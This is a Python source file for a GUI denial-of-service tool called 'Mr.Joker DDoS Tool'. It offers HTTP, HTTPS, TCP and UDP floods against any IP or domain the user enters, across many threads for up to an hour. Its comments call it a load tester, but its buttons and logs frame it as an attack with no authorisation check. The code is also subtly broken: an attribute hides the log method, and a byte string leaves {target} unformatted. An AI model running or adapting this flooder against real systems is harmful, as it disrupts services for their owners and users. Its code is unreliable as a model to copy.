#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
MR.JOKER DDoS TOOL v2.0
========================
Criado por: Mr.Joker
Filosofia: "Think. Build. Break. Secure."

Ferramenta de teste de carga (DDoS) com interface gráfica.
Suporta HTTP/HTTPS, TCP e UDP floods.
Log protegido contra acessos concorrentes.
Validação robusta de parâmetros.

Autor: Ghostroot
Data: 2026-12-07
Versão: 2.0
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import threading
import time
import socket
import requests
import asyncio
import aiohttp
import random
import os
import sys
import re
import ipaddress
from concurrent.futures import ThreadPoolExecutor

# =============================================================================
# CONFIGURAÇÃO GLOBAL
# =============================================================================

APP_NAME = "Mr.Joker DDoS Tool"
VERSION = "2.0"
CREATOR = "Mr.Joker"

# Cores temáticas Joker
COLOR_BG = "#1a1a1a"
COLOR_FG = "#ffffff"
COLOR_ACCENT = "#00ff00"  # Verde Joker
COLOR_SECONDARY = "#9b59b6"  # Roxo Joker
COLOR_BUTTON = "#2ecc71"
COLOR_BUTTON_HOVER = "#27ae60"
COLOR_LOG_BG = "#0d0d0d"
COLOR_LOG_FG = "#00ff00"

# Limites de segurança
MAX_THREADS = 100
MIN_THREADS = 1
MAX_DURATION = 3600  # 1 hora
MIN_DURATION = 1
MAX_PORT = 65535
MIN_PORT = 1

# =============================================================================
# CLASSE DE LOG PROTEGIDO
# =============================================================================

class ProtectedLog:
    def __init__(self):
        self.lock = threading.Lock()
        self.messages = []

    def add(self, message):
        """Adiciona mensagem ao log com proteção contra acessos concorrentes."""
        with self.lock:
            timestamp = time.strftime("%H:%M:%S")
            self.messages.append(f"[{timestamp}] {message}")

    def get_all(self):
        """Retorna todas as mensagens."""
        with self.lock:
            return list(self.messages)

    def clear(self):
        """Limpa o log."""
        with self.lock:
            self.messages.clear()


# =============================================================================
# CLASSE DO AGENTE DDoS
# =============================================================================

class MrJokerAgent:
    def __init__(self):
        self.is_running = False
        self.target = None
        self.port = 80
        self.protocol = "HTTP"
        self.threads = 10
        self.duration = 60
        self.log = ProtectedLog()
        self.executor = ThreadPoolExecutor(max_workers=MAX_THREADS)
        self.workers = []

    def log(self, message):
        """Adiciona mensagem ao log protegido."""
        self.log.add(message)

    def validate_target(self, target):
        """Valida se o alvo é um IP ou domínio válido."""
        try:
            # Tenta validar como IP
            ipaddress.ip_address(target)
            return True
        except ValueError:
            pass
        
        # Tenta validar como domínio
        domain_pattern = re.compile(
            r'^(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$'
        )
        if domain_pattern.match(target):
            return True
        
        return False

    def validate_port(self, port):
        """Valida se a porta está no intervalo válido."""
        return MIN_PORT <= port <= MAX_PORT

    def start_attack(self, target, port, protocol, threads, duration):
        """Inicia o ataque DDoS com validação."""
        # Validação dos parâmetros
        if not self.validate_target(target):
            self.log("❌ Alvo inválido. Insira um IP ou domínio válido.")
            return False

        if not self.validate_port(port):
            self.log(f"❌ Porta inválida. Deve estar entre {MIN_PORT} e {MAX_PORT}.")
            return False

        if not MIN_THREADS <= threads <= MAX_THREADS:
            self.log(f"❌ Número de threads inválido. Deve estar entre {MIN_THREADS} e {MAX_THREADS}.")
            return False

        if not MIN_DURATION <= duration <= MAX_DURATION:
            self.log(f"❌ Duração inválida. Deve estar entre {MIN_DURATION} e {MAX_DURATION} segundos.")
            return False

        # Configura o ataque
        self.target = target
        self.port = port
        self.protocol = protocol
        self.threads = threads
        self.duration = duration
        self.is_running = True
        self.log.clear()
        self.log(f"🎭 Ataque iniciado contra {target}:{port}")
        self.log(f"📡 Protocolo: {protocol}")
        self.log(f"🧵 Threads: {threads}")
        self.log(f"⏱️ Duração: {duration}s")

        # Inicia o ataque em uma thread separada
        threading.Thread(target=self._run_attack, args=(target, port, protocol, threads, duration), daemon=True).start()
        return True

    def stop_attack(self):
        """Para o ataque de forma segura."""
        self.is_running = False
        self.log("🛑 Ataque interrompido.")
        # Aguarda a finalização dos workers
        self.executor.shutdown(wait=False)

    def _run_attack(self, target, port, protocol, threads, duration):
        """Executa o ataque DDoS."""
        start_time = time.time()
        
        # Cria as threads de trabalho
        for i in range(threads):
            worker = threading.Thread(target=self._send_packets, args=(target, port, protocol, duration), daemon=True)
            worker.start()
            self.workers.append(worker)
        
        # Aguarda o tempo de duração
        while time.time() - start_time < duration and self.is_running:
            time.sleep(1)
        
        if not self.is_running:
            self.log("⚠️ Ataque interrompido pelo usuário.")
        else:
            self.log("✅ Ataque concluído.")
        
        # Aguarda a finalização de todos os workers
        for worker in self.workers:
            worker.join(timeout=5)
        self.workers.clear()

    def _send_packets(self, target, port, protocol, duration):
        """Envia pacotes de ataque com limites de tráfego."""
        start_time = time.time()
        packet_count = 0
        
        while time.time() - start_time < duration and self.is_running:
            try:
                if protocol == "HTTP":
                    self._http_flood(target, port)
                elif protocol == "HTTPS":
                    self._https_flood(target, port)
                elif protocol == "TCP":
                    self._tcp_flood(target, port)
                elif protocol == "UDP":
                    self._udp_flood(target, port)
                
                packet_count += 1
                
                # Limite de tráfego: pausa pequena entre pacotes para não sobrecarregar
                time.sleep(0.01)
                
            except Exception as e:
                self.log(f"❌ Erro no worker: {e}")
            
            # Verifica se deve parar
            if not self.is_running:
                break

        self.log(f"📊 Worker concluiu. Pacotes enviados: {packet_count}")

    def _http_flood(self, target, port):
        """Envia requisições HTTP flood com limites."""
        try:
            url = f"http://{target}:{port}"
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Connection": "keep-alive"
            }
            response = requests.get(url, headers=headers, timeout=5)
            self.log(f"🌐 HTTP Flood: Resposta {response.status_code}")
        except Exception as e:
            self.log(f"❌ HTTP Flood Error: {e}")

    def _https_flood(self, target, port):
        """Envia requisições HTTPS flood com limites."""
        try:
            url = f"https://{target}:{port}"
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Connection": "keep-alive"
            }
            response = requests.get(url, headers=headers, timeout=5, verify=False)
            self.log(f"🔒 HTTPS Flood: Resposta {response.status_code}")
        except Exception as e:
            self.log(f"❌ HTTPS Flood Error: {e}")

    def _tcp_flood(self, target, port):
        """Envia pacotes TCP flood com limites."""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((target, port))
            sock.send(b"GET / HTTP/1.1\r\nHost: {target}\r\n\r\n")
            sock.close()
            self.log(f"🔗 TCP Flood: Pacote enviado para {target}:{port}")
        except Exception as e:
            self.log(f"❌ TCP Flood Error: {e}")

    def _udp_flood(self, target, port):
        """Envia pacotes UDP flood com limites."""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(b"Hello, Joker!", (target, port))
            sock.close()
            self.log(f"📡 UDP Flood: Pacote enviado para {target}:{port}")
        except Exception as e:
            self.log(f"❌ UDP Flood Error: {e}")


# =============================================================================
# INTERFACE GRÁFICA (GUI)
# =============================================================================

class MrJokerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title(f"{APP_NAME} v{VERSION}")
        self.root.geometry("800x600")
        self.root.configure(bg=COLOR_BG)

        # Agente DDoS
        self.agent = MrJokerAgent()

        # Configuração da interface
        self.setup_ui()

    def setup_ui(self):
        """Configura a interface gráfica."""
        # Título
        title_label = tk.Label(
            self.root,
            text=f"🎭 {APP_NAME}",
            font=("Helvetica", 24, "bold"),
            fg=COLOR_ACCENT,
            bg=COLOR_BG
        )
        title_label.pack(pady=10)

        # Subtítulo
        subtitle_label = tk.Label(
            self.root,
            text=f"Por {CREATOR} | Think. Build. Break. Secure.",
            font=("Helvetica", 12),
            fg=COLOR_SECONDARY,
            bg=COLOR_BG
        )
        subtitle_label.pack(pady=5)

        # Frame de configuração
        config_frame = tk.Frame(self.root, bg=COLOR_BG)
        config_frame.pack(pady=10, padx=20, fill="x")

        # Alvo
        tk.Label(config_frame, text="Alvo (IP ou Domínio):", bg=COLOR_BG, fg=COLOR_FG).grid(row=0, column=0, sticky="w", padx=5, pady=5)
        self.target_entry = tk.Entry(config_frame, width=40, bg="#333333", fg=COLOR_FG, insertbackground=COLOR_ACCENT)
        self.target_entry.grid(row=0, column=1, padx=5, pady=5)

        # Porta
        tk.Label(config_frame, text="Porta:", bg=COLOR_BG, fg=COLOR_FG).grid(row=1, column=0, sticky="w", padx=5, pady=5)
        self.port_entry = tk.Entry(config_frame, width=10, bg="#333333", fg=COLOR_FG, insertbackground=COLOR_ACCENT)
        self.port_entry.insert(0, "80")
        self.port_entry.grid(row=1, column=1, padx=5, pady=5)

        # Protocolo
        tk.Label(config_frame, text="Protocolo:", bg=COLOR_BG, fg=COLOR_FG).grid(row=2, column=0, sticky="w", padx=5, pady=5)
        self.protocol_var = tk.StringVar(value="HTTP")
        protocol_options = ["HTTP", "HTTPS", "TCP", "UDP"]
        self.protocol_menu = ttk.Combobox(config_frame, textvariable=self.protocol_var, values=protocol_options, state="readonly")
        self.protocol_menu.grid(row=2, column=1, padx=5, pady=5)

        # Threads
        tk.Label(config_frame, text="Threads:", bg=COLOR_BG, fg=COLOR_FG).grid(row=3, column=0, sticky="w", padx=5, pady=5)
        self.threads_entry = tk.Entry(config_frame, width=10, bg="#333333", fg=COLOR_FG, insertbackground=COLOR_ACCENT)
        self.threads_entry.insert(0, "10")
        self.threads_entry.grid(row=3, column=1, padx=5, pady=5)

        # Duração
        tk.Label(config_frame, text="Duração (segundos):", bg=COLOR_BG, fg=COLOR_FG).grid(row=4, column=0, sticky="w", padx=5, pady=5)
        self.duration_entry = tk.Entry(config_frame, width=10, bg="#333333", fg=COLOR_FG, insertbackground=COLOR_ACCENT)
        self.duration_entry.insert(0, "60")
        self.duration_entry.grid(row=4, column=1, padx=5, pady=5)

        # Botões
        button_frame = tk.Frame(self.root, bg=COLOR_BG)
        button_frame.pack(pady=10)

        self.start_button = tk.Button(
            button_frame,
            text="🚀 Iniciar Ataque",
            command=self.start_attack,
            bg=COLOR_BUTTON,
            fg=COLOR_FG,
            font=("Helvetica", 14, "bold"),
            activebackground=COLOR_BUTTON_HOVER,
            relief="flat",
            padx=20,
            pady=10
        )
        self.start_button.pack(side="left", padx=10)

        self.stop_button = tk.Button(
            button_frame,
            text="🛑 Parar Ataque",
            command=self.stop_attack,
            bg="#e74c3c",
            fg=COLOR_FG,
            font=("Helvetica", 14, "bold"),
            activebackground="#c0392b",
            relief="flat",
            padx=20,
            pady=10
        )
        self.stop_button.pack(side="left", padx=10)

        # Log de atividade
        log_frame = tk.LabelFrame(self.root, text="📜 Log de Atividade", bg=COLOR_BG, fg=COLOR_FG, font=("Helvetica", 12, "bold"))
        log_frame.pack(pady=10, padx=20, fill="both", expand=True)

        self.log_text = scrolledtext.ScrolledText(
            log_frame,
            height=15,
            bg=COLOR_LOG_BG,
            fg=COLOR_LOG_FG,
            font=("Courier", 10),
            insertbackground=COLOR_ACCENT,
            relief="flat"
        )
        self.log_text.pack(padx=5, pady=5, fill="both", expand=True)

        # Atualiza o log periodicamente
        self.update_log()

    def start_attack(self):
        """Inicia o ataque."""
        target = self.target_entry.get().strip()
        port_str = self.port_entry.get().strip()
        protocol = self.protocol_var.get()
        threads_str = self.threads_entry.get().strip()
        duration_str = self.duration_entry.get().strip()

        # Validação dos campos numéricos
        try:
            port = int(port_str)
        except ValueError:
            messagebox.showerror("Erro", "Porta deve ser um número inteiro.")
            return

        try:
            threads = int(threads_str)
        except ValueError:
            messagebox.showerror("Erro", "Threads deve ser um número inteiro.")
            return

        try:
            duration = int(duration_str)
        except ValueError:
            messagebox.showerror("Erro", "Duração deve ser um número inteiro.")
            return

        # Inicia o ataque
        success = self.agent.start_attack(target, port, protocol, threads, duration)
        if success:
            self.start_button.config(state="disabled")
            self.stop_button.config(state="normal")
        else:
            # Mostra os erros no log
            for msg in self.agent.log.get_all():
                if msg.startswith("❌"):
                    messagebox.showerror("Erro de Validação", msg.replace("❌ ", ""))
                    break

    def stop_attack(self):
        """Para o ataque."""
        self.agent.stop_attack()
        self.start_button.config(state="normal")
        self.stop_button.config(state="disabled")

    def update_log(self):
        """Atualiza o log de atividade."""
        self.log_text.delete(1.0, tk.END)
        for message in self.agent.log.get_all():
            self.log_text.insert(tk.END, f"{message}\n")
        self.log_text.see(tk.END)
        self.root.after(1000, self.update_log)


# =============================================================================
# Ponto de Entrada
# =============================================================================

if __name__ == "__main__":
    root = tk.Tk()
    app = MrJokerGUI(root)
    root.mainloop()
